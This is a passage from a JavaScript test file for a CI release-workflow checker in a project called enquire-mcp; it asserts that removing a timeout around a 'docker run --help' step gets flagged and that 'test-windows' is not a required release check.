          "          out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help) || docker_status=$?",
          '          echo "timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help" >/dev/null\n' +
            "          out=$(docker run --rm enquire-mcp:ci --help) || docker_status=$?"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(REQUIRED_RELEASE_CHECKS).not.toContain("test-windows");
  }, 330_000);
});
